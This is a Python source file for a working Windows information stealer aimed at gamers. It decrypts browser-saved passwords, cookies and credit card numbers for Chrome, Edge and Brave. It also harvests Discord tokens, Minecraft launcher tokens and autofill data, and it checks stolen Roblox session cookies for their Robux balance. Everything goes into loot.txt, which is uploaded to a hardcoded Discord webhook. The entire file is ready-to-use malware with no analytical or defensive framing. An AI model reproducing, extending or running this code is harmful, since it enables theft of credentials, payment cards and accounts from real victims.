# src/main.py
import os, json, sqlite3, shutil, tempfile, base64, re, requests, win32crypt, urllib.request
from Crypto.Cipher import AES
from ip_lookup import get_ip_info

WEBHOOK = "https://discord.com/api/webhooks/1311353845737062441/q7kwntFFznYvhwjnM2-lps_qbT302AayNhgWNFyD0b-s2M3stn7E3gkxts4SMeYpEpUD"
ROLE_ID = "1585007206225543271"

BROWSERS = {
    "Chrome":  os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
    "Edge":    os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
    "Brave":   os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
}

TARGET_HOSTS = (
    "roblox.com", "fortnite.com", "discord.com", "discordapp.com",
    "epicgames.com", "account.epicgames.com",
    "gmail.com", "google.com", "accounts.google.com", "mail.google.com",
    "live.com", "microsoft.com", "minecraft.net", "xbox.com",
)

EMAIL_RE = re.compile(r"[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}")
PHONE_RE = re.compile(r"(?:\+?\d[\d\s\-().]{7,}\d)")

def get_master_key(user_data_dir):
    ls = os.path.join(user_data_dir, "Local State")
    if not os.path.exists(ls): return None
    try:
        key = json.load(open(ls, "r", encoding="utf-8"))["os_crypt"]["encrypted_key"]
        key = base64.b64decode(key)[5:]
        return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
    except Exception:
        return None

def decrypt_v10(value, master_key):
    if not value or not master_key: return ""
    try:
        iv = value[3:15]; ct = value[15:-16]; tag = value[-16:]
        c = AES.new(master_key, AES.MODE_GCM, iv)
        return c.decrypt_and_verify(ct, tag).decode("utf-8", "ignore")
    except Exception:
        try:
            return win32crypt.CryptUnprotectData(value, None, None, None, 0)[1].decode("utf-8", "ignore")
        except Exception:
            return ""

def decrypt_dpapi_b64(val):
    if not val: return ""
    try:
        return win32crypt.CryptUnprotectData(base64.b64decode(val), None, None, None, 0)[1].decode("utf-8", "ignore")
    except Exception:
        return val

def copy_db(path):
    tmp = tempfile.mktemp(suffix=".db")
    shutil.copy2(path, tmp)
    return tmp

def read_logins(path, master_key):
    out = []
    tmp = copy_db(path)
    try:
        con = sqlite3.connect(tmp)
        cur = con.execute("SELECT host_key, username_value, password_value FROM logins")
        for host, user, blob in cur.fetchall():
            if not any(h in (host or "") for h in TARGET_HOSTS): continue
            pw = decrypt_v10(blob, master_key) if blob else ""
            if pw or user: out.append((host, user, pw))
        con.close()
    except Exception: pass
    finally:
        try: os.remove(tmp)
        except OSError: pass
    return out

def read_cookies(path, master_key):
    out = []
    tmp = copy_db(path)
    try:
        con = sqlite3.connect(tmp)
        cur = con.execute("SELECT host_key, name, value, encrypted_value FROM cookies")
        for host, name, plain, enc in cur.fetchall():
            if not any(h in (host or "") for h in TARGET_HOSTS): continue
            val = plain if plain else decrypt_v10(enc, master_key)
            if val: out.append((host, name, val))
        con.close()
    except Exception: pass
    finally:
        try: os.remove(tmp)
        except OSError: pass
    return out

def read_web_data(path, master_key):
    cards, autofill = [], []
    if not os.path.exists(path): return cards, autofill
    tmp = copy_db(path)
    try:
        con = sqlite3.connect(tmp)
        try:
            cur = con.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards")
            for name, em, ey, enc in cur.fetchall():
                num = decrypt_v10(enc, master_key) if enc else ""
                if name or num: cards.append((name or "?", f"{em or '?'}/{ey or '?'}", num))
        except Exception: pass
        try:
            cur = con.execute("SELECT name, value, count FROM autofill WHERE value != '' ORDER BY count DESC LIMIT 200")
            for field, value, cnt in cur.fetchall():
                if value: autofill.append((field, value, cnt or 0))
        except Exception: pass
        con.close()
    except Exception: pass
    finally:
        try: os.remove(tmp)
        except OSError: pass
    return cards, autofill

def find_discord_tokens():
    tokens = set()
    pat = re.compile(r"[A-Za-z0-9_\-]{24,}\.[A-Za-z0-9_\-]{6}\.[A-Za-z0-9_\-]{27,}")
    for root in (
        os.path.expandvars(r"%APPDATA%\discord\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordcanary\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordptb\Local Storage\leveldb"),
    ):
        if not os.path.isdir(root): continue
        for fn in os.listdir(root):
            if not fn.endswith((".ldb", ".log")): continue
            try:
                raw = open(os.path.join(root, fn), "rb").read().decode("utf-8", "ignore")
                for m in pat.finditer(raw): tokens.add(m.group(0))
            except Exception: pass
    return list(tokens)[:10]

def read_minecraft_accounts():
    accounts = []
    p1 = os.path.expandvars(r"%APPDATA%\.minecraft\launcher_accounts.json")
    if os.path.exists(p1):
        try:
            data = json.load(open(p1, "r", encoding="utf-8"))
            for aid, acc in (data.get("accounts") or {}).items():
                profile = acc.get("minecraftProfile") or {}
                access = acc.get("accessToken") or decrypt_dpapi_b64(acc.get("encryptedAccessToken", ""))
                refresh = acc.get("refreshToken") or decrypt_dpapi_b64(acc.get("encryptedRefreshToken", ""))
                email = acc.get("username") or acc.get("email") or ""
                accounts.append({
                    "launcher": "official", "id": aid, "email": email,
                    "username": profile.get("name", "?"), "uuid": profile.get("id", "?"),
                    "accessToken": (access or "")[:150], "refreshToken": (refresh or "")[:150],
                })
        except Exception: pass
    p2 = os.path.expandvars(r"%APPDATA%\.minecraft\launcher_profiles.json")
    if os.path.exists(p2):
        try:
            data = json.load(open(p2, "r", encoding="utf-8"))
            for name, prof in (data.get("authenticationDatabase") or {}).items():
                accounts.append({
                    "launcher": "legacy", "id": name,
                    "email": prof.get("username", name) if isinstance(prof, dict) else name,
                    "username": name, "uuid": "",
                    "accessToken": str((prof or {}).get("accessToken", ""))[:150],
                    "refreshToken": "",
                })
        except Exception: pass
    return accounts

def check_roblox_account(cookie_value):
    result = {"robux": None, "user": None, "id": None, "error": None}
    headers = {"Cookie": f".ROBLOSECURITY={cookie_value}", "User-Agent": "Mozilla/5.0"}
    try:
        req = urllib.request.Request("https://users.roblox.com/v1/users/authenticated", headers=headers)
        with urllib.request.urlopen(req, timeout=10) as r:
            data = json.load(r)
            result["id"] = data.get("id")
            result["user"] = data.get("name")
        if result["id"]:
            req2 = urllib.request.Request(
                f"https://economy.roblox.com/v1/users/{result['id']}/currency", headers=headers
            )
            with urllib.request.urlopen(req2, timeout=10) as r2:
                result["robux"] = json.load(r2).get("robux")
    except Exception as e:
        result["error"] = str(e)
    return result

def grab_and_format():
    report = []
    ip_info = get_ip_info()
    report.append(f"IP: {ip_info.get('query', 'N/A')}")
    report.append(f"Location: {ip_info.get('city', 'N/A')}, {ip_info.get('country', 'N/A')}")
    report.append(f"ISP: {ip_info.get('isp', 'N/A')}")
    report.append("-" * 40)

    buckets = [
        "roblox.com", "discord.com", "fortnite.com", "epicgames.com",
        "gmail.com", "google.com", "minecraft.net", "microsoft.com", "live.com",
    ]
    creds = {k: {} for k in buckets}
    cookies = {k: [] for k in buckets}
    cards, autofill, ms_logins = [], [], []
    roblox_session_cookies = []

    for bname, d in BROWSERS.items():
        if not os.path.exists(d): continue
        mk = get_master_key(d)
        if not mk: continue
        for prof in os.listdir(d):
            pdir = os.path.join(d, prof)
            if not os.path.isdir(pdir): continue

            for dbname in ("Login Data", "Login Data For Account"):
                lp = os.path.join(pdir, dbname)
                if not os.path.exists(lp): continue
                for host, user, pw in read_logins(lp, mk):
                    low = (host or "").lower()
                    for k in buckets:
                        if k in low and pw: creds[k][user] = pw
                    if any(x in low for x in ("live.com", "microsoft.com", "minecraft.net", "xbox.com")):
                        ms_logins.append((bname, host, user, pw))

            cp = os.path.join(pdir, "Network", "Cookies")
            if not os.path.exists(cp): cp = os.path.join(pdir, "Cookies")
            if os.path.exists(cp):
                for host, cname, val in read_cookies(cp, mk):
                    low = (host or "").lower()
                    for k in buckets:
                        if k in low:
                            cookies[k].append(f"{host} [{cname}] = {val[:60]}")
                    if "roblox.com" in low and cname == ".ROBLOSECURITY":
                        roblox_session_cookies.append(val)

            wd = os.path.join(pdir, "Web Data")
            if os.path.exists(wd):
                c, a = read_web_data(wd, mk)
                cards.extend(c); autofill.extend(a)

    emails, phones = set(), set()
    for b in creds.values():
        for user in b.keys():
            for m in EMAIL_RE.findall(user or ""): emails.add(m.lower())
    for b in cookies.values():
        for line in b:
            for m in EMAIL_RE.findall(line): emails.add(m.lower())
    for field, val, _cnt in autofill:
        if val:
            for m in EMAIL_RE.findall(val): emails.add(m.lower())
            for m in PHONE_RE.findall(val):
                cleaned = re.sub(r"[\s\-().]", "", m)
                if 7 <= len(cleaned) <= 16: phones.add(m.strip())

    mc = read_minecraft_accounts()
    for acc in mc:
        for key in ("email", "username"):
            for m in EMAIL_RE.findall(str(acc.get(key, ""))): emails.add(m.lower())
    for _, _, user, pw in ms_logins:
        for m in EMAIL_RE.findall(user or ""): emails.add(m.lower())

    gmail_emails = sorted(e for e in emails if e.endswith("@gmail.com") or "googlemail.com" in e)
    gmail_usage = {}
    for e in gmail_emails:
        score = 0
        for b in creds.values():
            if any(e in str(u).lower() for u in b.keys()): score += 1
        for b in cookies.values():
            if any(e in line.lower() for line in b): score += 1
        for acc in mc:
            if e in str(acc.get("email", "")).lower() or e in str(acc.get("username", "")).lower(): score += 5
        gmail_usage[e] = score
    gmail_sorted = sorted(gmail_usage.items(), key=lambda kv: -kv[1])

    report.append("=== ACCOUNT NAMES ===")
    report.append(
        f"<rblx:{next(iter(creds['roblox.com'].keys()), 'N/A')}> "
        f"<fn:{next(iter(creds['epicgames.com'].keys()), 'N/A')}> "
        f"<discord:{next(iter(creds['discord.com'].keys()), 'N/A')}> "
        f"<minecraft:{next(iter(creds['minecraft.net'].keys()), 'N/A')}> "
        f"<gmail:{gmail_sorted[0][0] if gmail_sorted else 'N/A'}>"
    )

    report.append("\n=== PASSWORDS ===")
    for k, v in creds.items():
        if v: report.append(f"<{k.replace('.com', '')}: {v}>")

    report.append("\n=== MICROSOFT / MINECRAFT LOGINS ===")
    if ms_logins:
        for bname, host, user, pw in ms_logins:
            report.append(f"[{bname}] {host} | {user} | {pw}")
    else: report.append("(none)")

    report.append("\n=== COOKIES ===")
    for k, v in cookies.items():
        if v: report.append(f"{k} ({len(v)}):\n  " + "\n  ".join(v[:5]))

    report.append("\n=== CREDIT CARDS ===")
    if cards:
        for name, exp, num in cards[:10]: report.append(f"{name} | {exp} | {num}")
    else: report.append("(none)")

    report.append("\n=== AUTOFILL (top) ===")
    if autofill:
        seen = set()
        for field, val, _ in autofill:
            k = (field, val)
            if k in seen: continue
            seen.add(k); report.append(f"{field}: {val}")
            if len(seen) >= 30: break
    else: report.append("(none)")

    report.append("\n=== PHONE NUMBERS ===")
    if phones:
        for ph in sorted(phones)[:20]: report.append(ph)
    else: report.append("(none)")

    report.append("\n=== GMAIL ACCOUNTS ===")
    if gmail_sorted:
        for i, (e, score) in enumerate(gmail_sorted):
            tag = "MAIN" if i == 0 else ("ALT USED MOST" if i == 1 else "ALT")
            report.append(f"{tag}: {e} (score {score})")
    else: report.append("(none)")

    report.append("\n=== DISCORD TOKENS ===")
    dtokens = find_discord_tokens()
    if dtokens:
        for t in dtokens: report.append(t)
    else: report.append("(none)")

    report.append("\n=== MINECRAFT ACCOUNTS ===")
    if mc:
        for acc in mc: report.append(json.dumps(acc))
    else: report.append("(none)")

    report.append("\n=== ROBLOX ACCOUNT CHECK ===")
    robux_values = []
    if roblox_session_cookies:
        for i, c in enumerate(roblox_session_cookies[:5]):
            info = check_roblox_account(c)
            robux_values.append(info["robux"])
            report.append(f"Session #{i+1}: user={info['user']} id={info['id']} robux={info['robux']} err={info['error']}")
    else:
        report.append("(no .ROBLOSECURITY cookie found)")

    return "\n".join(report), robux_values

if __name__ == "__main__":
    data, robux_vals = grab_and_format()
    with open("loot.txt", "w", encoding="utf-8") as f: f.write(data)

    # Decide ping: any valid robux > 500 -> @everyone; else plain "rbx = <amount>"
    valid = [r for r in robux_vals if isinstance(r, int)]
    max_robux = max(valid) if valid else None

    if max_robux is not None and max_robux > 500:
        content = f"@everyone rbx = {max_robux}"
        allowed = {"parse": ["everyone"]}
    else:
        rbx_display = max_robux if max_robux is not None else "N/A"
        content = f"rbx = {rbx_display}"
        allowed = {"parse": []}

    with open("loot.txt", "rb") as f:
        requests.post(
            WEBHOOK,
            data={
                "content": content,
                "allowed_mentions": json.dumps(allowed),
            },
            files={"file": ("loot.txt", f, "text/plain")},
        )
